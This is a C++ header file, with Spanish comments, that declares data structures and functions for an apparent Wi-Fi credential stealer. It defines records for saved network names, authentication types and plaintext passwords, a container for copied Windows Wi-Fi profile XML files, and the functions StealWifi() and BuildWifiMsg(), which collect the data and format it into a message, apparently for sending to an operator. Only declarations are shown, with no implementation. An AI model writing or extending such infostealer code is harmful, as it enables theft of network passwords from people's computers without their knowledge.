#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct WifiNet {
    std::string ssid;
    std::string auth;
    std::string cipher;
    std::string password;  // "" si requiere admin / ausente
};

struct WifiFile {
    std::string rel;  // "Wifi/Profiles/<Guid>_<file>.xml"
    std::vector<uint8_t> data;
};

struct WifiOut {
    bool found = false;
    long nnets = 0;
    long nfiles = 0;
    std::vector<WifiNet> nets;
    std::vector<WifiFile> files;
    std::string summary;
};

WifiOut StealWifi();
std::string BuildWifiMsg(const WifiOut& w);
